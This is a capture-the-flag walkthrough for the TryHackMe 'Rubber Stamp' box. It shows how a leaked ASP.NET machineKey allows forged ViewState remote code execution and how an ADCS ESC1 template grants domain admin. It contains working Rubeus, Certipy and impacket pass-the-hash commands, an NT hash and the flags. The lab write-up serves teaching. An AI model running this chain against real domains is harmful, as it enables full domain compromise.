# Rubber Stamp — TryHackMe

**Target:** `<MACHINE_IP>` (DC `SRV01.rubberstamp.local`, IIS 10 + Active Directory + ADCS)

**Flags**
- User: `THM{m4ch1n3k3y_l34k_2_v13wst4t3_rc3}`
- Root: `THM{3sc1_c3rt_sp00f_2_d0m41n_4dm1n}`

---

## Recon

Full TCP scan reveals a Windows Domain Controller hosting IIS (80), AD (88/135/139/389/445/464/636/3268/3269), WinRM (5985), RDP (3389), and ADCS web enrollment (`/certsrv/`).

Web enumeration of the ASP.NET app (`/Home/Product`, `/Home/Team`, `/Contact`, `/legacy/RequestStatus.aspx`) turned up two high-value finds:

1. `GET /global.asax.bak` — the `Application_Error` source is served as a backup, revealing the app's debugging behavior.
2. `GET /legacy/RequestStatus.aspx?debug=true` — forces a 500 error that **dumps the ASP.NET `machineKey`** to the response.

## Foothold — ViewState Deserialization RCE

With the leaked `validationKey` / `decryptionKey` (`.NET 4.5+` ViewState crypto, `SP800-108` KDF with `validation=SHA1`), a forged `__VIEWSTATE` can be signed+encrypted and POSTed to `/legacy/RequestStatus.aspx`.

The `TextFormattingRunProperties` gadget (via `LosFormatter`) is deserialized server-side, giving command execution in the context of the IIS app-pool identity **`rubberstamp\svc-iisweb`**.

The forged payload is POSTed with `__VIEWSTATEGENERATOR=0CA456E0`:

```
POST /legacy/RequestStatus.aspx?id=1
__VIEWSTATE=<base64(iv || AES-CBC(gadget) || HMACSHA1(iv||ct))>
__VIEWSTATEGENERATOR=0CA456E0
```

Command output is exfiltrated over a reverse TCP channel back to the attacker. Reading the user flag:

```
type C:\Users\Public\user.txt
THM{m4ch1n3k3y_l34k_2_v13wst4t3_rc3}
```

`whoami /priv` shows only `SeMachineAccountPrivilege` — a low-privileged but domain-authenticated user.

## Privilege Escalation — ADCS ESC1

On-box enumeration (`certutil -CATemplates`, `certutil -getreg`) reveals:

- CA name: `rubberstamp-SRV01-CA`
- Template `PrivClientAuth`: Client Authentication EKU, **enrollee supplies subject**, enrollable by **Domain Users** → classic **ESC1**.

`svc-iisweb` has a cached Kerberos TGT. Extract a fresh TGT with an extractable session key using Rubeus:

```
Rubeus.exe tgtdeleg /nowrap
```

Convert the kirbi to a ccache and use Certipy (Kerberos auth, `-k -no-pass`) to confirm and exploit ESC1:

```
ticketConverter.py tgt.kirbi tgt.ccache

certipy-ad req -k -no-pass -username 'svc-iisweb@rubberstamp.local' \
    -target 'SRV01.rubberstamp.local' -ca 'rubberstamp-SRV01-CA' \
    -template 'PrivClientAuth' -upn 'administrator@rubberstamp.local'

certipy-ad auth -pfx administrator.pfx -dc-ip <MACHINE_IP> \
    -username administrator -domain rubberstamp.local
```

This yields the **Administrator NT hash** (`74e3ad5b3de0d7500114e727d4f073f9`). Use it to read the root flag:

```
impacket-wmiexec -hashes :74e3ad5b3de0d7500114e727d4f073f9 \
    rubberstamp.local/administrator@<MACHINE_IP> \
    'cmd.exe /c type C:\Users\Administrator\Desktop\root.txt'

THM{3sc1_c3rt_sp00f_2_d0m41n_4dm1n}
```

## Lessons

- A leaked ASP.NET `machineKey` is not just an integrity bug — it enables full ViewState deserialization RCE if a known gadget (`TextFormattingRunProperties`) is acceptable to the target's formatter.
- When a service account can enroll in an ESC1-vulnerable template, the cleanest pivot is **Rubeus tgtdeleg → ccache → certipy**, which sidesteps both password cracking and the target's broken on-box CSP key store.
